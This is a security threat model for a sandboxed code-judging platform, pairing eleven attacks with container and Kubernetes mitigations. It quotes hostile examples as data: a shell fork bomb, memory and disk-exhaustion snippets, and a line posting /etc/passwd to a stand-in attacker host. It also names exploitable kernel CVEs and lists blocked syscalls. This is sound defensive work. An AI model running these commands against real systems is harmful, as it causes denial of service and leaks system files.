# Threat Model

> What happens when an attacker submits hostile code to Gauntlet, and what stops them.

This document is the security spec of the platform. Every mitigation in here is enforced by code or container configuration and is checked by the sandbox test-suite in [`services/runner/tests/test_sandbox.py`](./services/runner/tests/test_sandbox.py).

---

## 1. Trust boundaries

```
   ┌──────────────────────────┐
   │  Untrusted: user input   │   source code, language choice, stdin
   └────────────┬─────────────┘
                │ HTTPS
   ┌────────────▼─────────────┐
   │  Trusted: control plane  │   api, runner orchestrator, database
   └────────────┬─────────────┘
                │  spawns
   ┌────────────▼─────────────┐
   │  Hostile: sandbox        │   the container running user code
   └──────────────────────────┘
```

- Anything **inside the sandbox** is assumed compromised. The control plane does not trust the sandbox's stdout — it only trusts the bytes it captured.
- The control plane is reachable from the sandbox **only by side channels we explicitly haven't allowed** (network, shared FS, IPC namespace) — all of those are cut.
- The platform operator trusts the host kernel. gVisor (`runsc`) is offered as an opt-in second layer when that trust is too generous.

---

## 2. Assets

| Asset | Sensitivity |
|---|---|
| Host kernel + root | Critical — escape gives the attacker the cluster |
| Other tenants' submissions / verdicts | High — leak ruins the leaderboard, possibly the grade |
| Platform secrets (`DJANGO_SECRET_KEY`, DB creds, Kafka SASL) | High |
| Compute time / electricity | Medium — crypto-mining is a financial DoS |
| Availability of the runner pool | Medium — DoS of judging blocks every user |

---

## 3. Attacker capabilities

We assume the attacker can:

- submit arbitrary source code in any supported language,
- submit arbitrary input bytes on stdin (within size limits),
- submit at the rate limit ceiling, from multiple accounts,
- read public problem statements and public test cases,
- read everything the frontend ships them (source maps, etc.).

We assume the attacker **cannot**:

- compromise the host kernel via a 0-day they're holding (out of scope — buy gVisor + patch),
- physically access the cluster,
- already have credentials to the control plane (covered by standard web-app auth — JWT, rotating secrets, HTTPS).

---

## 4. Threats and mitigations

### T1 — Fork bomb

**Attack.** `:(){ :|:& };:` or its Python equivalent (`os.fork()` in a loop). Goal: exhaust the host PID table or the cgroup PID limit, making other processes unschedulable.

**Mitigation.**
- `--pids-limit 64` on every sandbox container. When the limit is hit, `clone()` returns `EAGAIN`. The submission's process tree is capped; the host PID space is untouched.
- Wall-clock timeout (default 5 s) still applies — even if the fork attempt is cheap, the submission still dies on schedule.

**Verified by.** `test_sandbox.py::test_fork_bomb_is_contained`.

---

### T2 — Memory bomb

**Attack.** `x = [0] * (10 ** 12)` or repeated `numpy.zeros(...)`. Goal: OOM-kill the host, or at least the runner worker.

**Mitigation.**
- `--memory 256m` + `--memory-swap 256m` (swap = memory, i.e. **no swap allowed**). When the cgroup hits the limit, the kernel OOM-kills *the cgroup*, not the host. The runner receives an exit signal and reports `MEMORY_LIMIT_EXCEEDED`.
- Disabling swap matters: without it, the attacker can otherwise use swap as free real estate at the cost of trashing host I/O.

**Verified by.** `test_sandbox.py::test_memory_bomb_is_killed`.

---

### T3 — Infinite / busy loop

**Attack.** `while True: pass`. Goal: tie up a CPU core forever, denying service to other submissions.

**Mitigation.**
- Wall-clock timeout enforced by the runner (`docker stop --time 1`, then `docker kill` if needed).
- CPU-time `ulimit` (`RLIMIT_CPU`) set inside the container as a belt to the wall-clock suspenders — if `docker stop` is somehow delayed, the kernel itself sends `SIGXCPU`.
- `--cpus 1.0` to cap how much CPU one submission can ever consume relative to a single host core.

**Verified by.** `test_sandbox.py::test_infinite_loop_times_out`.

---

### T4 — Disk exhaustion / persistence

**Attack.** `open('/x', 'w').write('A' * 10**12)`, or write into `/var/log` to tamper with audit, or drop a persistent payload into a mounted directory.

**Mitigation.**
- The container is started with `--read-only`. The image filesystem is immutable.
- The only writable path is `/tmp`, mounted as `tmpfs` with `size=64m`. When full, `write()` returns `ENOSPC`.
- No bind-mounts from the host. The runner streams the source code in via `stdin` of the entrypoint or via `docker cp` into the tmpfs — never via a shared volume.

**Verified by.** `test_sandbox.py::test_root_fs_is_readonly`, `::test_tmp_quota_enforced`.

---

### T5 — Network exfiltration / C2

**Attack.** `requests.post("https://attacker.example/", data=open('/etc/passwd').read())`. Goal: leak data, fetch additional payloads, beacon to a C2 server.

**Mitigation.**
- `--network none`. The container has only a loopback interface. No DNS, no route, no socket can reach anywhere off-container.
- In Kubernetes, a `NetworkPolicy` denies all egress from the runner Pod namespace as defense in depth — even if a future feature mistakenly attaches a network, the policy still drops.

**Verified by.** `test_sandbox.py::test_no_network_egress`.

---

### T6 — Privilege escalation / capability abuse

**Attack.** Submission tries to mount a filesystem, use `ptrace` to attach to a sibling process, open a raw socket, load a kernel module, change UID.

**Mitigation.**
- `--cap-drop ALL`. The container has zero capabilities. `CAP_NET_RAW`, `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` are all gone — the syscalls fail with `EPERM`.
- `--security-opt no-new-privileges`. Even if the binary is suid (we don't ship any, but defense in depth), `execve` clears the privilege bits.
- Container runs as a non-root user (`USER 65534:65534` / `nobody:nogroup`). UID 0 inside the container does not exist.

**Verified by.** `test_sandbox.py::test_capabilities_are_dropped`.

---

### T7 — Kernel-surface attack via syscalls

**Attack.** Reach a kernel vulnerability through a syscall most workloads don't use — e.g. CVE-2022-0185 via `unshare(CLONE_NEWUSER)`, CVE-2022-2588 via `route4` filters, CVE-2023-0386 via `OverlayFS`.

**Mitigation.**
- Custom seccomp profile (`sandbox/seccomp/default.json`) with an **allow-list** of ~80 syscalls actually used by a Python interpreter. Everything else returns `EPERM` or kills the process with `SIGSYS`, depending on the rule.
- Removed syscalls include: `unshare`, `keyctl`, `bpf`, `add_key`, `userfaultfd`, `pivot_root`, `kexec_load`, `init_module`, `clone3` with namespace flags.
- gVisor (`--runtime=runsc`) is offered as an opt-in: it re-implements the syscall surface in user-space Go, dramatically shrinking the actual Linux kernel ABI the attacker can reach.

**Verified by.** `test_sandbox.py::test_blocked_syscalls_return_eperm`.

---

### T8 — Information disclosure via shared resources

**Attack.** Read `/proc/<pid of host process>/environ`, list other containers via `/proc/1/cgroup`, sniff CPU counters via `perf_event_open`.

**Mitigation.**
- The container has its own PID namespace — `/proc` shows only this container's processes.
- `/proc` is mounted with `hidepid=2` semantics inside our image build (Python image entrypoint sanity-checks this).
- `perf_event_open` is in the seccomp deny-list.
- IPC namespace is per-container (`--ipc=private`).

---

### T9 — Output as injection

**Attack.** The submission's stdout includes ANSI escape codes, terminal control sequences, or huge volumes meant to crash the verdict consumer.

**Mitigation.**
- Captured output is truncated to a hard cap (default 64 KB per stream) before being stored or shipped to the client.
- Output is treated as bytes — never `eval`'d, never `exec`'d, never interpolated into a shell command. The verdict path is `bytes → DB column → JSON-escaped → JSON over WebSocket`.

---

### T10 — Time-based side channels / leaderboard cheese

**Attack.** Submission times itself to leak hidden test inputs by measuring branch mispredictions / cache effects.

**Mitigation, partial.**
- Wall-clock measurements published to the client are rounded to 1 ms.
- Hidden test cases are run in randomized order.
- This class of attack is hard to fully prevent on shared hardware. Accepted as a residual risk for the public version; the threat is low for an interview-portfolio project.

---

### T11 — Resource starvation of the control plane

**Attack.** Submit 10 000 problems per second from a single account; flood the API with WebSocket connections; flood Kafka with junk.

**Mitigation.**
- Per-user rate limit via Redis token bucket (default 1 submission / 5 s, burst 5).
- Per-IP rate limit at the API gateway.
- WebSocket connections are auth-scoped: one client can only subscribe to its own submissions or to public leaderboards.

---

## 5. Defense in depth at the platform level

Beyond the per-container hardening, the platform layout itself limits damage:

- **Runners are cattle.** Each runner worker holds zero persistent state. If one is compromised, kill it; the queue moves on.
- **Runners are network-segmented.** In K8s, the runner namespace has a `NetworkPolicy` that allows only egress to Postgres, Redis, and Kafka, on their specific ports. Even a compromised runner can't reach the internet.
- **No secrets in the sandbox.** Sandbox containers receive only the source code and the test input on stdin. They do not see `DJANGO_SECRET_KEY`, DB creds, or AWS metadata — environment is empty by construction.
- **The runner process itself is also non-root**, so the chain "submission escapes sandbox → still trapped inside the (also-restricted) runner container".

---

## 6. What we are *not* defending against (yet)

- **Hardware side channels** (Spectre / Meltdown / RowHammer between tenants). Single-tenant runner pods are the answer; out of scope here.
- **A genuinely 0-day kernel exploit** the attacker holds in their pocket and chooses to burn on a HackerRank clone. Realistic mitigation = gVisor + a patched, recent host kernel.
- **Social engineering of platform operators.** No technical control fixes that.

---

## 7. Mitigation matrix (one-line summary)

| ID  | Threat                  | Primary control                          | Defense in depth                        |
|-----|-------------------------|------------------------------------------|-----------------------------------------|
| T1  | Fork bomb               | `--pids-limit 64`                         | Wall-clock + CPU-time timeout           |
| T2  | Memory bomb             | `--memory 256m` (no swap)                 | OOM-kills only the cgroup               |
| T3  | Busy loop               | Wall-clock timeout + `RLIMIT_CPU`         | `--cpus 1.0`                            |
| T4  | Disk exhaustion         | `--read-only` + tmpfs `size=64m`          | No bind-mounts                          |
| T5  | Network exfiltration    | `--network none`                          | K8s NetworkPolicy deny-all-egress       |
| T6  | Privilege escalation    | `--cap-drop ALL` + `no-new-privileges`    | Non-root user inside container          |
| T7  | Kernel-surface          | Custom seccomp allow-list                 | Optional gVisor runtime                 |
| T8  | Info disclosure         | PID/IPC namespacing + seccomp             | `/proc` with `hidepid`                  |
| T9  | Output injection        | Output bytes truncated + never eval'd     | JSON-escaped end-to-end                 |
| T10 | Timing side channels    | Rounded timing + randomized test order    | Residual risk accepted                  |
| T11 | Control-plane DoS       | Redis token bucket rate limit             | Per-IP gateway limit                    |
